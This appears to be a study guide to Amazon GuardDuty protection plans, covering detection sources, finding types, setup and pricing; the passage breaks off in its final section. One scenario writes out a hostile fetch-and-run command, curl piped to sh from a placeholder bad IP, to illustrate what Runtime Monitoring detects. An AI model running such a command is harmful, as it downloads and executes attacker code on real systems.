# Amazon GuardDuty 

---

## 1. What is a Protection Plan?

GuardDuty's **foundational** detection (Part 1) watches three things: API calls, EC2 network traffic and DNS lookups. That catches a lot, but it can't see:

- Who is reading or deleting **objects inside S3**
- What is happening **inside Kubernetes**
- What **processes** run inside a server or container
- Who is **logging in to databases**
- What **Lambda functions** connect to
- Whether a **file is malware**

A **protection plan** is an optional add-on that gives GuardDuty **one more data source** for one type of resource. Each plan is turned on/off separately and billed separately.

```
Foundational GuardDuty  =  sees the building's doors, visitors and phone calls
+ S3 Protection         =  also watches the file room
+ EKS Protection        =  also watches the Kubernetes control room
+ Runtime Monitoring    =  also puts a camera inside every room (agent)
+ RDS Protection        =  also watches the database login desk
+ Lambda Protection     =  also watches calls made by serverless functions
+ Malware Protection    =  also X-rays files for malware
```

---

## 2. All Plans at a Glance

| Plan | Supported services | Data source it adds | Agent? | On by default for new accounts? |
|---|---|---|---|---|
| S3 Protection | Amazon S3 | CloudTrail S3 data events | No | Yes (trial) |
| EKS Protection | Amazon EKS | Kubernetes audit logs | No | Yes (trial) |
| Runtime Monitoring | EKS, ECS (incl. Fargate), EC2 | OS process / file / network events | **Yes** | **No** |
| RDS Protection | Aurora, RDS (supported engines), Aurora Serverless v2 | DB login activity | No | Yes (trial) |
| Lambda Protection | AWS Lambda | Lambda network activity | No | Yes (trial) |
| AI Protection | Bedrock, Bedrock AgentCore, SageMaker AI | AI service CloudTrail events | No | Yes (trial) |
| Malware Protection for EC2 | EC2, containers on EC2 | EBS volume contents | No | Yes (trial) |
| Malware Protection for S3 | Amazon S3 | Uploaded object contents | No | Configured per bucket |
| Malware Protection for AWS Backup | EBS snapshots, AMIs, Backup recovery points | Backup contents | No | Yes (no trial) |

**Rules to remember:**
- A brand-new GuardDuty account gets all plans except Runtime Monitoring turned on under the 30-day trial.
- An existing account does **not** automatically get a plan that AWS launches later — you must turn it on.
- Every plan can be turned off any time.
- Plans are **per account, per Region**.

**Console path:** GuardDuty console → left menu → **Protection plans** → choose the plan.

---

## 3. S3 Protection

### 3.1 In simple words
Foundational GuardDuty sees "someone changed the bucket policy". S3 Protection also sees "someone downloaded 50,000 files from the bucket at 2 am" or "someone deleted every object".

### 3.2 Supported
| Supported | Not supported |
|---|---|
| All S3 general purpose buckets in the account and Region | Object **content** inspection (use Malware Protection for S3 / Macie) |
| Object-level API activity | Misconfiguration checks as compliance (use Config / Security Hub) |

### 3.3 What it watches
**CloudTrail S3 data events** — object-level API calls:

| API | What it tells GuardDuty |
|---|---|
| `GetObject` | Someone read/downloaded an object |
| `PutObject` | Someone uploaded/overwrote an object |
| `DeleteObject`, `DeleteObjects` | Objects deleted |
| `ListObjects`, `ListObjectsV2` | Someone browsing bucket contents |
| `CopyObject` | Objects copied (possibly to another account) |
| `RestoreObject` | Glacier objects restored |

### 3.4 How it works — step by step
1. You turn on S3 Protection. GuardDuty starts getting **its own copy** of S3 data events. You don't need to turn on S3 data events in your CloudTrail trail (which would cost extra).
2. For each bucket, GuardDuty learns **who normally accesses it**, from where, how often, and which APIs.
3. Every new data event is checked:
   - Is the caller IP on a threat list or Tor? → threat intel finding
   - Is the volume/pattern unusual for this caller and bucket? → anomaly finding
   - Is this a known bad pattern (e.g. access from a pentest OS)? → rule finding
4. S3 events also feed **Extended Threat Detection**, so S3 data theft can be linked with earlier credential misuse into one **attack sequence** finding.

### 3.5 Real scenario
```
09:00  IAM user "reports-app" normally calls GetObject ~200 times/day
       from an EC2 in ap-south-1.
02:13  Same user's key calls ListObjectsV2 on 14 buckets from an IP
       in another country.
02:20  48,000 GetObject calls on "customer-documents" bucket.
02:45  DeleteObjects on the same bucket.

GuardDuty:
  • Discovery:S3/AnomalousBehavior
  • Exfiltration:S3/AnomalousBehavior
  • Impact:S3/AnomalousBehavior.Delete
  • AttackSequence:S3/CompromisedData  (Critical) — links all of the above
```

### 3.6 Common findings
| Finding | Plain meaning |
|---|---|
| `Discovery:S3/AnomalousBehavior` | Unusual listing/browsing of buckets |
| `Exfiltration:S3/AnomalousBehavior` | Unusual large-scale reading of data |
| `Impact:S3/AnomalousBehavior.Delete` | Unusual deletion of objects |
| `Impact:S3/AnomalousBehavior.Write` | Unusual writes (possible ransomware overwrite) |
| `Impact:S3/AnomalousBehavior.Permission` | Unusual permission changes on objects |
| `UnauthorizedAccess:S3/TorIPCaller` | S3 accessed through Tor |
| `UnauthorizedAccess:S3/MaliciousIPCaller.Custom` | Access from an IP on your threat list |
| `PenTest:S3/KaliLinux` | Access from a Kali Linux machine |
| `Policy:S3/BucketBlockPublicAccessDisabled` | Block Public Access turned off |
| `Stealth:S3/ServerAccessLoggingDisabled` | Bucket access logging turned off |

### 3.7 Console setup
GuardDuty → **Protection plans → S3 Protection** → **Enable**. (Org admin: choose auto-enable for members.)

### 3.8 Advantages
- Detects **data theft and ransomware-style deletion** — the most damaging S3 attacks
- No need to pay for CloudTrail S3 data events in your own trail
- Strengthens Extended Threat Detection (AWS recommends it for this)
- No agents, no bucket configuration changes

### 3.9 Limitations
- Doesn't look **inside** objects (no malware or PII detection)
- Doesn't report a public bucket as a config issue unless someone changes the setting
- Data lakes / log buckets with billions of requests can make it expensive
- Baseline needs time; a new bucket has no history

### 3.10 Billing variable
| Variable | Unit | Example price |
|---|---|---|
| S3 data events analysed | Per million events per month (tiered, prorated) | $0.80 per million (first 500 M), $0.40 per million (next 500 M) |

**What makes it expensive:** analytics jobs (Athena, EMR, Glue) reading many small objects, log-delivery buckets, backup tools listing buckets frequently.

---

## 4. EKS Protection

### 4.1 In simple words
Kubernetes has its own "API" — every `kubectl` command, every pod creation, every permission change goes through the Kubernetes API server and is recorded in **audit logs**. EKS Protection lets GuardDuty read those logs and spot attacks on the cluster itself.

### 4.2 Supported
| Supported | Not supported |
|---|---|
| Amazon EKS clusters (control plane audit logs) | Self-managed Kubernetes on EC2 |
| | What happens **inside** containers (that's Runtime Monitoring) |

### 4.3 What it watches
Kubernetes audit log events:
- Who created/deleted pods, deployments, services
- Who ran `kubectl exec` / `attach` / `port-forward`
- RBAC changes (roles, role bindings, cluster-admin grants)
- Secrets accessed
- Anonymous or unauthenticated requests
- Which container images were deployed

### 4.4 How it works — step by step
1. You enable EKS Protection. GuardDuty reads audit logs **directly from EKS**. You don't need to enable EKS control-plane logging to CloudWatch (that would cost extra).
2. Each audit event is checked against:
   - Threat intel (is the caller IP malicious/Tor?)
   - Known Kubernetes attack patterns (privileged pods, host mounts, anonymous admin)
   - Anomaly models (unusual user, unusual API, unusual namespace)
3. Findings are linked to the cluster, namespace, pod and Kubernetes user.

### 4.5 Real scenario
```
A developer accidentally binds "system:anonymous" to cluster-admin.
An internet scanner finds the open API server.
It creates a privileged pod with the node's root filesystem mounted
and runs a cryptominer image.

GuardDuty (EKS Protection):
  • Policy:Kubernetes/AnonymousAccessGranted
  • Discovery:Kubernetes/SuccessfulAnonymousAccess
  • PrivilegeEscalation:Kubernetes/PrivilegedContainer
  • Persistence:Kubernetes/ContainerWithSensitiveMount
  • Execution:Kubernetes/ExecInKubeSystemPod (if exec used)
```

### 4.6 Common findings
| Finding | Plain meaning |
|---|---|
| `Policy:Kubernetes/AnonymousAccessGranted` | Anonymous users were given permissions |
| `Discovery:Kubernetes/SuccessfulAnonymousAccess` | An unauthenticated request succeeded |
| `PrivilegeEscalation:Kubernetes/PrivilegedContainer` | A container was started in privileged mode |
| `Persistence:Kubernetes/ContainerWithSensitiveMount` | Container mounts a sensitive host path |
| `Execution:Kubernetes/ExecInKubeSystemPod` | Someone ran exec in a kube-system pod |
| `CredentialAccess:Kubernetes/MaliciousIPCaller` | Kubernetes API called from a malicious IP |
| `Impact:Kubernetes/MaliciousIPCaller` | Changes made from a malicious IP |
| `Policy:Kubernetes/AdminAccessToDefaultServiceAccount` | Default service account given admin |

### 4.7 Console setup
GuardDuty → **Protection plans → EKS Protection** → **Enable** (EKS Audit Log Monitoring).

### 4.8 Advantages
- No agent, no add-on, no cluster change
- Catches **control-plane attacks** (RBAC abuse, anonymous access) that node-level tools miss
- Saves the cost of shipping audit logs to CloudWatch for detection

### 4.9 Limitations
- API activity only — **doesn't see processes inside containers** (pair with Runtime Monitoring)
- EKS only
- Busy clusters with many controllers/operators generate many audit events → higher cost

### 4.10 Billing variable
| Variable | Unit | Example price |
|---|---|---|
| EKS audit log events analysed | Per million events per month (tiered, prorated) | $1.60 per million (first 100 M), $0.80 per million (next 100 M) |

---

## 5. Runtime Monitoring

### 5.1 In simple words
All the other plans watch from **outside** — logs and API calls. Runtime Monitoring puts a small **security agent inside** your servers and containers so GuardDuty can see what processes run, which files they touch and which network connections they make. It's the "camera inside every room".

### 5.2 Supported
| Supported | Not supported |
|---|---|
| Amazon EKS (EC2 worker nodes, EKS Auto Mode) | **EKS on AWS Fargate** |
| Amazon ECS on AWS Fargate | Unsupported OS / kernel versions (check the prerequisites page) |
| Amazon ECS on EC2 | |
| Standalone Amazon EC2 instances | |

### 5.3 What it watches
| Event type | Examples |
|---|---|
| Process events | New process started, command-line arguments, parent process |
| File events | Files created, modified, executed (e.g. new binary in `/tmp`) |
| Network events | Outbound connections, listening ports, DNS queries |
| Privilege events | Process gaining root, capability changes |
| Container events | Container start, container escape attempts |

### 5.4 How the agent is deployed

| Resource | How the agent runs | Management options |
|---|---|---|
| EKS | EKS add-on → DaemonSet (one agent pod per node) | Automatic or manual |
| EC2 | Installed through Systems Manager (SSM) | Automatic or manual |
| ECS on Fargate | Sidecar container added to each task | **Automatic only** |

**Automatic agent configuration** means GuardDuty:
- Installs the agent
- Updates it when new versions come out
- Creates a **VPC endpoint** so the agent can send data privately (no internet needed)

**Manual** means you install and update the agent yourself (useful when you control change windows strictly).

### 5.5 How it works — step by step
```
1. You enable Runtime Monitoring + choose automatic agent management
   for EKS / ECS Fargate / EC2.
2. GuardDuty deploys the agent and creates a VPC endpoint
   (com.amazonaws.<region>.guardduty-data) in each VPC.
3. Agent hooks into the OS kernel (using eBPF on Linux) and records
   process, file and network events.
4. Events are sent to GuardDuty through the VPC endpoint.
5. GuardDuty analyses them with threat intel + behaviour rules.
6. Findings include the exact process, command line, container,
   pod, image and node.
```

### 5.6 Real scenario
```
A Node.js app in an EKS pod has a remote code execution bug.
Attacker sends a crafted request. The app runs:
  /bin/sh -c "curl http://<bad-ip>/x.sh | sh"
x.sh downloads a miner into /tmp, makes it executable, and runs it.
It also opens a reverse shell back to the attacker.

GuardDuty (Runtime Monitoring):
  • Execution:Runtime/NewBinaryExecuted       (binary run from /tmp)
  • Execution:Runtime/ReverseShell
  • CryptoCurrency:Runtime/BitcoinTool.B!DNS
  • Each finding shows: pod name, namespace, image, process tree,
    command line, remote IP
```
Without Runtime Monitoring, you'd likely see only the network-level miner finding — not the exact pod, process and command.

### 5.7 Common findings
| Finding | Plain meaning |
|---|---|
| `Execution:Runtime/NewBinaryExecuted` | A newly created/modified binary was executed |
| `Execution:Runtime/ReverseShell` | A reverse shell was opened |
| `Execution:Runtime/SuspiciousCommand` | A suspicious command line was run |
| `PrivilegeEscalation:Runtime/ContainerMountsHostDirectory` | Container accessing the host filesystem |
| `PrivilegeEscalation:Runtime/DockerSocketAccessed` | Process accessed the Docker socket (container escape risk) |
| `DefenseEvasion:Runtime/ProcessInjection.Proc` | Process injection attempt |
| `CryptoCurrency:Runtime/BitcoinTool.B` | Crypto mining from inside the workload |
| `Backdoor:Runtime/C&CActivity.B` | Command-and-control traffic from a process |

### 5.8 Console setup
1. GuardDuty → **Protection plans → Runtime Monitoring** → **Enable**
2. Under **Automated agent configuration**, enable for **Amazon EKS**, **AWS Fargate (ECS only)**, **Amazon EC2** as needed
3. Optional: use **inclusion/exclusion tags** to control which clusters/instances get the agent
4. Check **Runtime coverage** tab → each resource should show **Healthy**

### 5.9 Advantages
- **Deepest visibility** of all plans — exact process, command and container
- Works on **Fargate (ECS)** where you can't install your own security tools
- Automatic agent install/update and VPC endpoint creation
- Flow logs from instances with the agent aren't charged separately under foundational pricing

### 5.10 Limitations
- **Needs an agent** → small CPU/memory use, OS and kernel compatibility requirements
- **Not on by default**, not auto-enabled in the trial
- **EKS on Fargate not supported**
- Agent needs network path to GuardDuty (VPC endpoint); restrictive VPC/DNS setups can break it
- Running another security agent (e.g. third-party EDR) on the same host needs testing
- Coverage gaps appear as "Unhealthy" — must be monitored

### 5.11 Billing variable
| Variable | Unit | Example price |
|---|---|---|
| vCPUs monitored | Per vCPU per month, prorated by vCPU-hours (tiered) | $1.50 per vCPU (first 500), $0.75 per vCPU (after 500) |

**Note:** Cost depends on **vCPUs**, not number of containers. A 16-vCPU node costs 4× a 4-vCPU node, regardless of how many pods it runs.

---

## 6. RDS Protection

### 6.1 In simple words
Attackers who steal database passwords or brute-force them don't show up in AWS API logs — they talk to the database directly. RDS Protection lets GuardDuty see **database login activity** and spot suspicious logins.

### 6.2 Supported
| Supported | Not supported |
|---|---|
| Aurora MySQL-compatible (supported versions) | Engines/versions not on the support list |
| Aurora PostgreSQL-compatible (supported versions) | SQL injection inside the app |
| Amazon RDS (supported engines/versions) | Query content analysis (unless data activity monitoring is on) |
| Aurora Serverless v2 | |

> Check the "RDS Protection supported databases" page for exact engine versions — older versions are often not supported.

### 6.3 What it watches
- Successful and failed **logins**
- Which DB user, from which IP, at what time
- Login frequency patterns
- (Optional, extra cost) **data activity** monitoring

### 6.4 How it works — step by step
1. You enable RDS Protection. GuardDuty starts receiving login events directly from the DB service — **no parameter group change, no restart, no performance impact**.
2. It builds a **login profile** per database: normal users, client IPs, login times, failure rates.
3. New logins are compared with the profile and threat intel.
4. Findings show DB instance, DB user, remote IP and the pattern.

### 6.5 Real scenario
```
An Aurora PostgreSQL cluster is accidentally made publicly accessible.
Bots try 12,000 username/password combinations over 3 hours.
One attempt succeeds with "postgres / Welcome@123".

GuardDuty (RDS Protection):
  • CredentialAccess:RDS/AnomalousBehavior.FailedBruteForce
  • CredentialAccess:RDS/AnomalousBehavior.SuccessfulBruteForce  (High)
```

### 6.6 Common findings
| Finding | Plain meaning |
|---|---|
| `CredentialAccess:RDS/AnomalousBehavior.SuccessfulLogin` | Unusual successful login |
| `CredentialAccess:RDS/AnomalousBehavior.FailedBruteForce` | Many failed logins (attempt) |
| `CredentialAccess:RDS/AnomalousBehavior.SuccessfulBruteForce` | Brute force that **succeeded** |
| `CredentialAccess:RDS/MaliciousIPCaller.SuccessfulLogin` | Successful login from a malicious IP |
| `CredentialAccess:RDS/TorIPCaller.SuccessfulLogin` | Successful login through Tor |
| `Discovery:RDS/MaliciousIPCaller` | Malicious IP probing the DB |

### 6.7 Console setup
GuardDuty → **Protection plans → RDS Protection** → **Enable**.

### 6.8 Advantages
- No DB changes, no agent, no performance impact
- Detects database credential compromise that network/API logs miss
- Especially useful for databases reachable from outside the VPC

### 6.9 Limitations
- Login activity only by default
- Supported engines/versions only
- Doesn't detect attacks that use the application's own valid DB connection (e.g. SQL injection)

### 6.10 Billing variables
| Variable | Unit | Example price |
|---|---|---|
| Provisioned instance vCPUs — login activity | Per vCPU per month | $1.00 |
| Provisioned instance vCPUs — data activity | Per vCPU per month (needs login activity on) | $3.00 |
| Aurora Serverless v2 | Per ACU per month | $0.25 |

---

## 7. Lambda Protection

### 7.1 In simple words
If a Lambda function is compromised (for example through a malicious npm package), it may start calling attacker servers or mining crypto. Lambda Protection watches **where your functions connect to on the network**.

### 7.2 Supported
| Supported | Not supported |
|---|---|
| AWS Lambda functions (in a VPC and not in a VPC) | Function **code** scanning (use Inspector) |
| | Logic/behaviour inside the code |

### 7.3 How it works — step by step
1. You enable Lambda Protection.
2. GuardDuty monitors **network activity logs** produced when functions run, starting with VPC Flow Logs for Lambda traffic.
3. Destinations are checked against threat intel (C2 servers, mining pools, malicious IPs) and unusual patterns.
4. Findings point to the function name, version and remote endpoint.

### 7.4 Real scenario
```
A Lambda function uses a third-party library. A new version of that
library (pulled in a recent deploy) contains hidden code that sends
environment variables (including secrets) to an attacker server.

GuardDuty (Lambda Protection):
  • Backdoor:Lambda/C&CActivity.B  or
  • UnauthorizedAccess:Lambda/MaliciousIPCaller.Custom
```

### 7.5 Common findings
| Finding | Plain meaning |
|---|---|
| `Backdoor:Lambda/C&CActivity.B` | Function talking to a command-and-control server |
| `CryptoCurrency:Lambda/BitcoinTool.B` | Function connecting to crypto-mining pools |
| `Trojan:Lambda/BlackholeTraffic` | Function trying to reach a blackholed IP |
| `Trojan:Lambda/DropPoint` | Function sending data to a known drop point |
| `UnauthorizedAccess:Lambda/TorClient` | Function connecting to Tor |

### 7.6 Console setup
GuardDuty → **Protection plans → Lambda Protection** → **Enable**.

### 7.7 Advantages
- No code or configuration change to functions
- Catches supply-chain attacks that "phone home"

### 7.8 Limitations
- Network activity only — doesn't see what the code does internally
- Doesn't find vulnerable libraries before they're exploited (Inspector does)

### 7.9 Billing variable
| Variable | Unit | Example price |
|---|---|---|
| Lambda network activity logs analysed | Per GB per month | $1.00 per GB (100 GB ≈ $100/month) |

---

## 8. AI Protection

### 8.1 In simple words
Attackers with stolen keys increasingly use them to run **expensive AI models** for free (on your bill), or to tamper with AI agents and guardrails. AI Protection watches activity on AWS AI services.

### 8.2 Supported
- Amazon Bedrock
- Amazon Bedrock AgentCore
- Amazon SageMaker AI

### 8.3 How it works
1. GuardDuty reads CloudTrail events from these services (model invocations, guardrail changes, model access requests).
2. It flags anomalous model invocations, unusual model access, guardrail removal, and **cost harvesting** (sudden heavy use of large models from unusual identities/locations).

### 8.4 Advantages
- Covers a new, fast-growing attack target with no setup

### 8.5 Limitations
- Newer plan; finding types are still expanding
- Doesn't inspect prompt/response content for harmful content (use Bedrock Guardrails)

### 8.6 Billing variable
- Check the pricing page for the current unit (based on AI service activity analysed).

---

## 9. Malware Protection — How Malware Scanning Works

### 9.1 In simple words
All the earlier plans look at **behaviour** ("this server is talking to a bad IP"). Malware Protection looks at **files** ("this file on disk is a known trojan").

### 9.2 Three Malware Protection plans

| Plan | Scans | When | Needs GuardDuty on? |
|---|---|---|---|
| **For EC2** | EBS volumes attached to EC2 and containers on EC2 | After a suspicious finding, or on demand | Yes |
| **For S3** | Objects uploaded to selected buckets | Every upload, or on demand | **No** — can run alone |
| **For AWS Backup** | EBS snapshots, AMIs, Backup recovery points | On backup / on demand | Yes |

### 9.3 Common design (all three)
- **Agentless** — nothing installed on your servers
- Scans a **copy** of data (snapshot or object read) — no performance hit
- Uses malware signatures, file hashes and heuristics from AWS and partner engines
- Detects trojans, backdoors, ransomware, cryptominers, web shells, rootkits, potentially unwanted apps
- **Detects only** — doesn't delete or clean files

---

## 10. Malware Protection for EC2

### 10.1 Supported
| Supported | Not supported |
|---|---|
| EBS volumes attached to EC2 instances | **AWS Fargate** workloads (EKS or ECS) |
| Containers running on EC2 (ECS on EC2, EKS EC2 nodes) | Instance store volumes |
| EKS Auto Mode managed instances | EBS volumes **larger than 2 TB (2,048 GB)** |
| Unencrypted volumes | Volumes encrypted with the AWS-managed `aws/ebs` key (snapshot can't be shared) — verify on "Supported EBS volumes" page |
| Volumes encrypted with a customer-managed KMS key (key must allow GuardDuty) | |

### 10.2 Two scan types

| | GuardDuty-initiated scan | On-demand scan |
|---|---|---|
| **Trigger** | GuardDuty raises a finding suggesting malware on an instance/container (e.g. C2 traffic, mining) | You start it with the instance ARN |
| **Finding needed?** | Yes | No |
| **Plan setting needed?** | Must be enabled | No (GuardDuty must be on) |
| **Frequency** | At most once per 24 hours per resource | Next scan allowed 1 hour after the previous one started |
| **Tag-based include/exclude** | Yes | No (you pick the ARN directly) |
| **Free trial** | Yes (30 days) | No |
| **Best for** | Automatic confirmation of a suspicious finding | Incident response, pre-production checks, audits |

### 10.3 How it works — step by step

```
┌─ YOUR ACCOUNT ──────────────────────────────────────────────┐
│ 1. Trigger                                                   │
│    • GuardDuty finding (e.g. Backdoor:EC2/C&CActivity.B)     │
│    • or you click "Start on-demand malware scan"             │
│                                                              │
│ 2. GuardDuty's service-linked role creates SNAPSHOTS of      │
│    every attached EBS volume                                 │
│                                                              │
│ 3. Snapshots are SHARED with a GuardDuty service account     │
└───────────────────────────┬──────────────────────────────────┘
                            ▼
┌─ GUARDDUTY SERVICE ACCOUNT ─────────────────────────────────┐
│ 4. Temporary EBS volumes are created from the snapshots      │
│ 5. Volumes are mounted on a scanning host                    │
│ 6. Files are scanned (signatures + heuristics); archives     │
│    are opened up to the supported depth                      │
│ 7. Temporary volumes are deleted                             │
└───────────────────────────┬──────────────────────────────────┘
                            ▼
┌─ RESULT ────────────────────────────────────────────────────┐
│ Malware found  → Finding: Execution:EC2/MaliciousFile        │
│                  (or Execution:ECS/…, Execution:Container/…) │
│                  with file path, file hash, threat name      │
│                  + snapshot kept IF retention is ON          │
│ Nothing found  → Scan status "Completed – Clean"             │
│ Your snapshots → deleted (unless retained)                   │
└──────────────────────────────────────────────────────────────┘
```

**Why the instance isn't affected:** the scan happens on a copy of the disk in AWS's own account. The instance keeps running normally.

### 10.4 Real scenario
```
02:10  Foundational GuardDuty raises Backdoor:EC2/C&CActivity.B on
       instance i-0abc (web server talking to a known C2 IP).
02:11  GuardDuty-initiated malware scan starts automatically.
02:25  Scan finds /var/www/html/uploads/img.php = PHP web shell,
       and /tmp/.x/kworker = cryptominer.
02:25  Findings: Execution:EC2/MaliciousFile (2 files, with paths + hashes)
       Snapshot retained for forensics.
02:26  EventBridge → SNS alert to SOC; Lambda moves instance to
       isolation security group.
```

### 10.5 Findings
| Finding | Plain meaning |
|---|---|
| `Execution:EC2/MaliciousFile` | Malware found on an EC2 instance's EBS volume |
| `Execution:ECS/MaliciousFile` | Malware found in an ECS container on EC2 |
| `Execution:Kubernetes/MaliciousFile` | Malware found in an EKS container on EC2 |
| `Execution:Container/MaliciousFile` | Malware found in a standalone container |
| `Execution:EC2/SuspiciousFile` | File looks suspicious (lower confidence, e.g. potentially unwanted) |

### 10.6 Settings explained
| Setting | What it does | Recommendation |
|---|---|---|
| **GuardDuty-initiated scan** | Turns automatic scans on/off | On |
| **Snapshot retention** | Keeps snapshots **only when malware is found** | On for prod (forensic evidence); costs EBS snapshot storage |
| **Scan options with tags** | Include only tagged resources, or exclude tagged resources | Exclude dev/test if cost matters |
| **`GuardDutyExcluded` tag** | Global exclusion for both scan types | Use for resources you never want scanned |

### 10.7 Console setup
1. GuardDuty → **Protection plans → Malware Protection for EC2**
2. Turn on **GuardDuty-initiated malware scan**
3. **Edit** → enable **Retain scanned snapshots when malware is detected** (optional)
4. **Edit scan options** → include/exclude by tag (optional)
5. For an on-demand scan: **Malware scans → Start on-demand scan** → paste the instance ARN
6. View results: **Malware scans** page (status, volumes scanned, result)

**Prerequisite for encrypted volumes:** the customer-managed KMS key policy must allow GuardDuty's service-linked role to use the key.

### 10.8 Advantages
- **Agentless**, no performance impact
- Automatic scans **only when there's a reason** → low cost
- Confirms whether a suspicious finding is real malware
- On-demand scans for incident response and audits
- Retained snapshots give **forensic evidence**

### 10.9 Limitations
- No **Fargate** support
- Volumes over **2 TB** not scanned
- `aws/ebs` (AWS-managed key) encrypted volumes can't be scanned
- Automatic scans **once per 24 hours max** per resource
- File size, number of files, and archive depth limits apply (see "Quotas in Malware Protection for EC2")
- Doesn't **remove** malware — you must rebuild/clean
- Point-in-time scan, not real-time file monitoring (Runtime Monitoring covers behaviour in real time)

### 10.10 Billing variables
| Variable | Unit | Example price |
|---|---|---|
| EBS data scanned | Per GB of attached volume data scanned per month (prorated) | $0.03 per GB |
| Retained snapshots | Normal EBS snapshot storage | Billed by EBS |
| Temporary snapshots | Created during the scan | Billed by EBS for the short time they exist |
| Volumes > 2 TB | Not scanned | Not charged |

---

## 11. Malware Protection for S3

### 11.1 In simple words
Every time someone uploads a file to a protected bucket, GuardDuty scans it for malware and tells you the result — optionally by **tagging the object**, so you can block access to infected files.

### 11.2 Supported
| Supported | Not supported |
|---|---|
| Buckets **in your own account** | Buckets in another account (even for a delegated admin) |
| Buckets **in the Region selected** in the console | Cross-Region buckets |
| New objects and new object versions | Existing objects (unless scanned on demand) |
| Whole bucket or specific **prefixes** | Objects above the size limit (check "Quotas in Malware Protection for S3") |
| SSE-S3 and SSE-KMS encrypted objects (role needs KMS decrypt) | |

### 11.3 Two ways to use it

| | With GuardDuty enabled | Independently (no GuardDuty) |
|---|---|---|
| GuardDuty detector | Exists | Not needed |
| Malware found → GuardDuty finding | Yes | **No** |
| Results to EventBridge | Yes | Yes (default event bus) |
| Results to CloudWatch metrics | Yes | Yes |
| Object tagging | Optional | Optional |
| Setup method | Console | Console |
| Typical user | Security team with full GuardDuty | App team that only needs "scan uploads" |

### 11.4 How it works — step by step
```
1. SETUP
   • Choose bucket (and optional prefixes)
   • Choose or create an IAM role that lets GuardDuty:
       - read objects (s3:GetObject, versions)
       - write tags (s3:PutObjectTagging) if tagging is on
       - decrypt with KMS (if SSE-KMS)
       - manage the EventBridge rule it needs
   • Turn tagging ON / OFF

2. UPLOAD
   A user or app uploads invoice.pdf → S3 emits an "Object Created" event

3. SCAN
   GuardDuty receives the event → reads the object using the IAM role
   → scans it (archives are unpacked up to the supported depth)

4. RESULT
   • EventBridge event with scan result
   • CloudWatch metrics updated (objects scanned, threats found)
   • If tagging ON → object gets a tag, e.g.
       GuardDutyMalwareScanStatus = NO_THREATS_FOUND
                                  | THREATS_FOUND
                                  | UNSUPPORTED
                                  | ACCESS_DENIED
                                  | FAILED
   • If GuardDuty enabled → finding Object:S3/MaliciousFile when infected

5. YOUR AUTOMATION acts on the result
```

> Confirm the exact tag key and values on the AWS "Capabilities of Malware Protection for S3" page before writing bucket policies against them.

### 11.5 Real scenario — customer document upload portal
```
Problem: A loan app lets customers upload KYC documents (PDF/JPG).
         Back-office staff open them. One malicious PDF could
         compromise the staff network.

Design:
  Upload bucket ──► Malware Protection for S3 (tagging ON)
        │
        │  Bucket policy:
        │  DENY s3:GetObject for back-office role
        │  UNLESS tag GuardDutyMalwareScanStatus = NO_THREATS_FOUND
        │
        ├── NO_THREATS_FOUND → staff can open the file
        │
        └── THREATS_FOUND → EventBridge rule → Lambda:
                • copies object to quarantine bucket (restricted)
                • deletes it from upload bucket
                • alerts SOC via SNS
```
Result: infected files can never be opened by staff, even for a few seconds.

### 11.6 Common findings / results
| Result | Meaning |
|---|---|
| `NO_THREATS_FOUND` | Clean |
| `THREATS_FOUND` | Malware detected; GuardDuty finding `Object:S3/MaliciousFile` if GuardDuty is enabled |
| `UNSUPPORTED` | Object couldn't be scanned (e.g. too large, unsupported format/encryption) |
| `ACCESS_DENIED` | IAM role couldn't read the object (check role / KMS / bucket policy) |
| `FAILED` | Scan error — retry or investigate |

### 11.7 Console setup
1. GuardDuty → **Malware Protection for S3** → **Enable**
2. **Protect bucket** → choose bucket → choose **all objects** or **specific prefixes**
3. Choose **tag scanned objects**: On / Off
4. Choose IAM role: create new (recommended) or use existing
5. **Save** → upload a test file (e.g. the harmless EICAR test file) to confirm results and tags

### 11.8 Advantages
- Scans **every upload automatically**, no code changes in the app
- Can run **without full GuardDuty** — cheap entry point
- **Tag + bucket policy** blocks infected files before download
- Prefix filtering keeps cost low
- Free tier: 1,000 objects and 1 GB per month

### 11.9 Limitations
- Only **new** uploads scanned automatically
- **Own account, same Region** only
- Object size and archive depth limits (see quotas page)
- No GuardDuty finding in independent mode — must use EventBridge/CloudWatch
- Doesn't quarantine or delete — you build that
- IAM role, KMS key policy and bucket policy must all line up; mistakes show up as `ACCESS_DENIED`
- Tagging adds S3 API calls (cost) and counts toward the 10-tag-per-object S3 limit

### 11.10 Billing variables
| Variable | Unit | Example price |
|---|---|---|
| Data scanned | Per GB scanned per month | $0.09 per GB |
| Objects evaluated | Per 1,000 objects per month | $0.215 per 1,000 |
| S3 API requests (GET to read, PUT for tagging) | Normal S3 request pricing | Billed by S3 |
| Free tier | 1,000 requests + 1 GB per month | Scan-on-demand API not covered |

**Note:** Many small files cost more per GB than few large files, because of the per-object charge.

---

## 12. Malware Protection for AWS Backup

### 12.1 In simple words
During a ransomware attack, the worst mistake is **restoring a backup that already contains the malware**. This plan scans your backups so you know which restore points are clean.

### 12.2 Supported
| Supported | Not supported |
|---|---|
| EBS snapshots | Backup types not listed (e.g. RDS, DynamoDB, EFS backups — verify current list) |
| EC2 AMIs | |
| AWS Backup recovery points (for supported resource types) | |

### 12.3 How it works — step by step
1. Enable the plan and choose which backups to scan (by backup plan / vault / resource, or on demand).
2. When a backup/recovery point is created (or you start an on-demand scan), GuardDuty reads the backup data.
3. Files inside are scanned for malware.
4. The recovery point is marked clean or infected; infected ones generate findings with file details.
5. During recovery, you pick the **latest clean** recovery point.

### 12.4 Real scenario
```
Day 0     Attacker gets into a file server, plants ransomware loader,
          waits quietly.
Day 1-10  Nightly AWS Backup jobs back up the infected server.
Day 11    Ransomware encrypts everything.

Without this plan: team restores Day-10 backup → loader comes back →
                   re-encrypted.
With this plan:    Day-1 to Day-10 recovery points flagged as infected.
                   Day-0 recovery point = clean → restore from Day 0.
```

### 12.5 Advantages
- Gives a **verified clean restore point** — critical for ransomware recovery
- No agent, no impact on production
- Fits into existing AWS Backup plans

### 12.6 Limitations
- **No free trial, no free tier**
- Scanning large backup volumes daily can be expensive — scope to critical systems
- Limited to supported backup types

### 12.7 Billing variables
| Variable | Unit | Example price |
|---|---|---|
| Backup data scanned | Per GB scanned per month | $0.05 per GB |
| AWS Backup storage | Normal Backup pricing | Billed by AWS Backup |

---

## 13. How the Plans Work Together

One attack, seen by many plans:

```
1. Attacker exploits an app in an EKS pod
      └─► Runtime Monitoring: Execution:Runtime/ReverseShell

2. Attacker reads node's instance role credentials and uses them from laptop
      └─► Foundational: InstanceCredentialExfiltration.OutsideAWS

3. Attacker creates a privileged pod via Kubernetes API
